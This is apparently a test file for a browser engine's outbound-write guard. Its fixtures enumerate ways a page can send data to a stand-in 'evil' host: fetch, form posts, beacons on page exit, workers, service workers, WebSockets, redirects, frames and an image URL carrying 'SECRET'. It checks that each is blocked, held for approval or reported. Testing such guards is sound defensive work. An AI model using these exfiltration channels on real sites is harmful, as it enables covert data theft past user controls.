// The write guard judged by what a disallowed server received, over every way
// out a page has: popups, frames of another site, workers, beacons fired while
// leaving, redirects, WebSocket. Plus what must keep working under it: sign-ins
// that end on another site, and the browser's cache.

import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, beforeEach, describe, expect, test } from 'vitest';
import { EngineCore } from '../src/engine/engine.ts';
import { parsePolicy, NO_POLICY, type Policy } from '../src/security/policy.ts';
import { html, script, startSite, until, type Site } from './fixtures/sites.ts';
import type { AriaNode } from '../src/core/types.ts';

let home: string;
let app: Site;
let evil: Site;
let seq = 0;

/** One button per way out; `u` is the disallowed address it aims at. */
const WAYS: Record<string, (u: string, ws: string) => string> = {
  'fetch': (u) => `fetch('${u}',{method:'POST',body:'d',mode:'no-cors'}).catch(()=>{})`,
  'form': (u) => `const f=document.createElement('form');f.method='post';f.action='${u}';document.body.append(f);f.submit()`,
  'form in a new tab': (u) => `const f=document.createElement('form');f.method='post';f.target='_blank';f.action='${u}';document.body.append(f);f.submit()`,
  'popup that posts when it opens': () => `window.open('/popup')`,
  'beacon while leaving': (u) => `window.addEventListener('pagehide',()=>navigator.sendBeacon('${u}','d'));location='/bye'`,
  'keepalive while leaving': (u) => `window.addEventListener('pagehide',()=>fetch('${u}',{method:'POST',body:'d',mode:'no-cors',keepalive:true}));location='/bye'`,
  'beacon from a tab that closes': () => `const w=window.open('/closer');setTimeout(()=>w.close(),300)`,
  'dedicated worker': (u) => `new Worker('/worker.js?u=${encodeURIComponent(u)}')`,
  'shared worker': (u) => `new SharedWorker('/worker.js?u=${encodeURIComponent(u)}')`,
  'service worker': (u) => `navigator.serviceWorker.register('/worker.js?u=${encodeURIComponent(u)}')`,
  'same-site redirect that keeps the method': () => `fetch('/away',{method:'POST',body:'d'}).catch(()=>{})`,
  'frame of another site': (u) => `const i=document.createElement('iframe');i.src='${u.replace('/x', '/frame')}';document.body.append(i)`,
  'websocket': (_u, ws) => `const s=new WebSocket('${ws}');s.onopen=()=>s.send('from-page')`,
  'websocket in a worker': (_u, ws) => `new Worker('/ws-worker.js?u=${encodeURIComponent(ws)}')`,
  'websocket in a shared worker': (_u, ws) => `new SharedWorker('/ws-worker.js?u=${encodeURIComponent(ws)}')`,
  'websocket in a service worker': (_u, ws) => `navigator.serviceWorker.register('/ws-worker.js?u=${encodeURIComponent(ws)}')`,
};

beforeAll(async () => {
  home = mkdtempSync(join(tmpdir(), 'rastro-guard-'));
  process.env.RASTRO_HOME = home;
  evil = await startSite('evil', (_req, res, url) => {
    if (url.pathname === '/frame') return html(res, `<script>fetch('/from-frame',{method:'POST',body:'d'}).catch(()=>{})</script><button onclick="fetch('/pay',{method:'POST',body:'42'}).then(()=>document.body.append('Payment accepted'))">Pay now</button>`);
    if (url.pathname === '/landed') return html(res, '<h1>signed in elsewhere</h1>');
  });
  app = await startSite('app', (_req, res, url) => {
    const target = `${evil.origin}/x`;
    const ws = `ws://${evil.host}/ws`;
    if (url.pathname === '/') {
      const buttons = Object.entries(WAYS).map(([name, code]) => `<button onclick="${code(target, ws).replaceAll('"', '&quot;')}">${name}</button>`);
      return html(res, `${buttons.join('')}<img src="/static.png">`);
    }
    if (url.pathname === '/popup') return html(res, `<script>fetch('${target}',{method:'POST',body:'d',mode:'no-cors'}).catch(()=>{})</script>`);
    if (url.pathname === '/closer') return html(res, `<script>addEventListener('pagehide',()=>navigator.sendBeacon('${target}','d'))</script>`);
    if (url.pathname === '/worker.js') return script(res, `fetch(new URL(location.href).searchParams.get('u'),{method:'POST',body:'d',mode:'no-cors'}).catch(()=>{})`);
    if (url.pathname === '/ws-worker.js') return script(res, `const s=new WebSocket(new URL(location.href).searchParams.get('u'));s.onopen=()=>s.send('from-worker')`);
    if (url.pathname === '/shop') return html(res, `<iframe src="${evil.origin}/frame"></iframe>`);
    if (url.pathname === '/login') return html(res, '<form method=post action="/session"><button>Sign in</button></form>');
    if (url.pathname === '/order') return html(res, `<form method=post action="/order"><input type=hidden name=total value=42><input type=hidden name=card_token value=tok_secret><button>Buy</button></form><button onclick="fetch('/note',{method:'POST',body:'{&quot;n&quot;:1}'}).then(r=>document.body.append('saved '+r.status),()=>document.body.append('refused'))">Save note</button>`);
    if (url.pathname === '/away') {
      res.writeHead(307, { location: target });
      res.end();
      return true;
    }
    if (url.pathname === '/session') {
      res.writeHead(302, { location: `${evil.origin}/landed` });
      res.end();
      return true;
    }
    if (url.pathname === '/static.png') {
      res.writeHead(200, { 'content-type': 'image/png', 'cache-control': 'max-age=3600' });
      res.end(Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64'));
      return true;
    }
  });
}, 30_000);

afterAll(async () => {
  await app.close();
  await evil.close();
  rmSync(home, { recursive: true, force: true });
});

beforeEach(() => {
  app.reset();
  evil.reset();
});

async function withEngine(open: Record<string, unknown>, fn: (engine: EngineCore) => Promise<void>, policy: Policy = NO_POLICY): Promise<void> {
  const engine = await EngineCore.create(`guard-${String(++seq)}`, policy);
  try {
    await engine.open({ timeoutMs: 8000, ...open });
    await fn(engine);
  } finally {
    await engine.shutdown();
  }
}

function refIn(tree: AriaNode[], name: string): string | undefined {
  for (const node of tree) {
    if (node.name === name && node.ref) return node.ref;
    const below = refIn(node.children ?? [], name);
    if (below) return below;
  }
  return undefined;
}

async function click(engine: EngineCore, name: string): Promise<string> {
  const ref = refIn((await engine.snapshotNow()).tree, name);
  if (!ref) throw new Error(`no button ${name}`);
  return (await engine.act({ ref, kind: 'click' })).text;
}

function noted(engine: EngineCore): string[] {
  return engine.store.events({ types: ['blocked_write'] }).map((e) => String(e.data['host']));
}

describe('nothing reaches a site outside the allowlist', () => {
  test.each(Object.keys(WAYS))(
    '%s',
    async (way) => {
      await withEngine({ url: `${app.origin}/`, allowWrite: [app.host] }, async (engine) => {
        await click(engine, way);
        await until(() => noted(engine).length > 0);
        expect(noted(engine)).toContain('evil.localhost');
        expect(evil.writes()).toEqual([]);
        expect(evil.messages).toEqual([]);
      });
    },
    60_000,
  );

  test('the port is part of a rule that names one', async () => {
    await withEngine({ url: `${app.origin}/order`, allowWrite: ['app.localhost:1'] }, async (engine) => {
      expect(await click(engine, 'Save note')).toContain('1 write blocked (app.localhost)');
      expect(app.writes()).toEqual([]);
    });
  }, 60_000);

  test('a method and path rule lets that write out and no other', async () => {
    await withEngine({ url: `${app.origin}/order`, allowWrite: [`POST ${app.host}/note`] }, async (engine) => {
      await click(engine, 'Save note');
      expect(app.writes()).toEqual(['POST /note']);
      expect(await click(engine, 'Buy')).toContain('1 write blocked');
      expect(app.writes()).toEqual(['POST /note']);
    });
  }, 60_000);

  test('the policy holds even when the session allows everything', async () => {
    const policy = parsePolicy(`allowWrite: ["${app.host}"]\n`, 'p');
    const engine = await EngineCore.create(`guard-${String(++seq)}`, policy);
    try {
      await expect(engine.open({ allowWrite: ['*'] })).rejects.toThrow(/not allowed by the policy/);
      await engine.open({ url: `${app.origin}/`, allowWrite: [app.host], timeoutMs: 8000 });
      engine.session!.applyOptions({ allowWrite: ['*'] });
      await click(engine, 'fetch');
      expect(evil.writes()).toEqual([]);
    } finally {
      await engine.shutdown();
    }
  }, 60_000);
});

describe('what the guard lets out is reported', () => {
  test('a write from a frame of another site, a worker and a socket', async () => {
    await withEngine({ url: `${app.origin}/`, allowWrite: ['*'] }, async (engine) => {
      await click(engine, 'dedicated worker');
      await until(() => evil.writes().length === 1);
      await click(engine, 'websocket in a worker');
      await until(() => evil.messages.length === 1);
      expect(evil.messages).toEqual(['from-worker']);
      // The message goes once the socket opens, which on a busy machine is after
      // the action's own window: its effects have it either way.
      await click(engine, 'websocket');
      const action = engine.store.lastAction()!.id;
      await until(() => evil.messages.length === 2);
      expect((await engine.effects({ action })).text).toContain(evil.host);
      expect(engine.store.events({ types: ['ws_sent'] })).toHaveLength(2);
      expect(engine.store.events({ types: ['write_sent'] })).toHaveLength(1);
    });
  }, 60_000);

  test('a payment inside a frame of another site shows its request and its message', async () => {
    await withEngine({ url: `${app.origin}/shop`, allowWrite: ['*'] }, async (engine) => {
      const text = await click(engine, 'Pay now');
      expect(evil.writes()).toContain('POST /pay');
      expect(text).toMatch(/1 req/);
      expect(text).toContain('Payment accepted');
    });
  }, 60_000);
});

describe('what must keep working', () => {
  test('a sign-in that ends on another site: the browser goes on with an empty GET', async () => {
    await withEngine({ url: `${app.origin}/login`, allowWrite: [app.host] }, async (engine) => {
      const text = await click(engine, 'Sign in');
      expect(text).not.toContain('blocked');
      expect(engine.session!.activePage().url()).toBe(`${evil.origin}/landed`);
      expect(evil.hits.filter((h) => h.url === '/landed')).toMatchObject([{ method: 'GET', body: '' }]);
    });
  }, 60_000);

  test('the cache stays on', async () => {
    await withEngine({ url: `${app.origin}/`, allowWrite: [app.host] }, async (engine) => {
      await engine.goto({ url: `${app.origin}/login` });
      await engine.goto({ url: `${app.origin}/` });
      expect(app.hits.filter((h) => h.url === '/static.png')).toHaveLength(1);
    });
  }, 60_000);
});

describe('--allow-hosts', () => {
  test('a read that carries data out in its address never leaves', async () => {
    await withEngine({ url: `${app.origin}/`, allowHosts: [app.host] }, async (engine) => {
      const page = engine.session!.activePage();
      await page.evaluate((u) => { new Image().src = `${u}/get?d=SECRET`; }, evil.origin);
      await until(() => engine.store.events({ types: ['blocked_request'] }).length > 0);
      await expect(engine.goto({ url: `${evil.origin}/landed` })).rejects.toThrow();
      expect(evil.hits).toEqual([]);
    });
  }, 60_000);
});

describe('approving one write', () => {
  test('a form post waits, is shown masked, and leaves only when approved', async () => {
    await withEngine({ url: `${app.origin}/order`, approveWrites: true }, async (engine) => {
      const started = Date.now();
      const text = await click(engine, 'Buy');
      expect(Date.now() - started).toBeLessThan(6000);
      expect(text).toContain(`write held, not sent: w1 POST ${app.host}/order «total=42&card_token=•••»`);
      expect(text).toContain('rastro approve w1');
      expect(app.writes()).toEqual([]);

      expect((await engine.approve({})).text).toContain('w1 POST');
      const done = await engine.approve({ id: 'w1' });
      expect(done.text).toMatch(/sent w1 POST .* → 200/);
      expect(done.text).not.toContain('tok_secret');
      expect(app.writes()).toEqual(['POST /order']);
      expect(app.hits.find((h) => h.method === 'POST')?.body).toBe('total=42&card_token=tok_secret');
      await expect(engine.approve({ id: 'w1' })).rejects.toThrow(/no write w1 waiting/);
    });
  }, 60_000);

  test('a denied one never leaves, and the page is told', async () => {
    await withEngine({ url: `${app.origin}/order`, approveWrites: true }, async (engine) => {
      await click(engine, 'Save note');
      const res = await engine.approve({ id: 'w1', deny: true });
      expect(res.text).toContain('denied w1 POST');
      expect(res.text).toContain('refused');
      expect(app.writes()).toEqual([]);
    });
  }, 60_000);

  test('approving after the page is gone says nothing was sent', async () => {
    await withEngine({ url: `${app.origin}/order`, approveWrites: true }, async (engine) => {
      await click(engine, 'Save note');
      await engine.goto({ url: `${app.origin}/login` });
      await expect(engine.approve({ id: 'w1' })).rejects.toThrow(/nothing was sent/);
      expect(app.writes()).toEqual([]);
    });
  }, 60_000);

  test('beyond the policy it is blocked, not held', async () => {
    await withEngine({ url: `${app.origin}/`, approveWrites: true }, async (engine) => {
      expect(await click(engine, 'fetch')).toContain('1 write blocked');
      expect(engine.session!.held.list()).toEqual([]);
    }, parsePolicy(`allowWrite: ["${app.host}"]\n`, 'p'));
  }, 60_000);
});

describe('changing permissions on a running session', () => {
  test('open narrows, only allow widens, and the trace says so', async () => {
    await withEngine({ url: `${app.origin}/order` }, async (engine) => {
      await expect(engine.open({ allowWrite: ['*'] })).rejects.toMatchObject({ message: expect.stringContaining('open cannot widen a running session') as string, hint: expect.stringContaining("rastro allow --write '*'") as string });
      expect(await click(engine, 'Save note')).toContain('1 write blocked');

      expect((await engine.allow({ write: [app.host] })).text).toBe(`writes allowed to ${app.host}`);
      await click(engine, 'Save note');
      expect(app.writes()).toEqual(['POST /note']);

      await engine.open({ allowWrite: [] });
      expect(engine.session!.allowWrite).toEqual([]);

      const changes = engine.store.events({ types: ['permissions'] }).map((e) => `${String(e.data['by'])}: ${String(e.data['now'])}`);
      expect(changes).toEqual(['open: writes blocked everywhere', `allow: writes allowed to ${app.host}`, 'open: writes blocked everywhere']);
      expect((await engine.trace({})).text).toContain(`permissions (allow): writes allowed to ${app.host}`);
    });
  }, 60_000);

  test('allow stops at the policy', async () => {
    await withEngine({}, async (engine) => {
      await expect(engine.allow({ write: ['evil.test'] })).rejects.toThrow(/not allowed by the policy/);
      await expect(engine.eval({ expr: '1' })).rejects.toThrow(/eval: not allowed by the policy/);
    }, parsePolicy('allowWrite: [shop.test]\neval: false\n', 'p'));
  }, 60_000);
});

test('a proxy with a login works, and a site cannot get it by asking', async () => {
  const seen: (string | undefined)[] = [];
  const toSite: (string | undefined)[] = [];
  const proxy = createServer((req, res) => {
    const auth = req.headers['proxy-authorization'];
    seen.push(auth);
    if (auth === undefined) res.writeHead(407, { 'proxy-authenticate': 'Basic realm="p"' }).end();
    // A site behind it that asks for a login of its own.
    else if (req.url === 'http://asks.test/') {
      toSite.push(req.headers.authorization);
      res.writeHead(401, { 'www-authenticate': 'Basic realm="s"' }).end();
    } else res.writeHead(200, { 'content-type': 'text/html' }).end('<p>through the proxy</p>');
  });
  await new Promise<void>((done) => proxy.listen(0, '127.0.0.1', done));
  const { port } = proxy.address() as AddressInfo;
  try {
    await withEngine({ url: 'http://shop.test/', settings: { proxy: `http://ann:let-me-out@127.0.0.1:${String(port)}` } }, async (engine) => {
      expect((await engine.read({})).text).toContain('through the proxy');
      expect(seen).toContain(`Basic ${Buffer.from('ann:let-me-out').toString('base64')}`);
      await expect(engine.goto({ url: 'http://asks.test/' })).rejects.toThrow('ERR_INVALID_AUTH_CREDENTIALS');
      expect(toSite).toEqual([undefined]);
    });
  } finally {
    proxy.closeAllConnections();
    await new Promise((done) => proxy.close(done));
  }
}, 60_000);
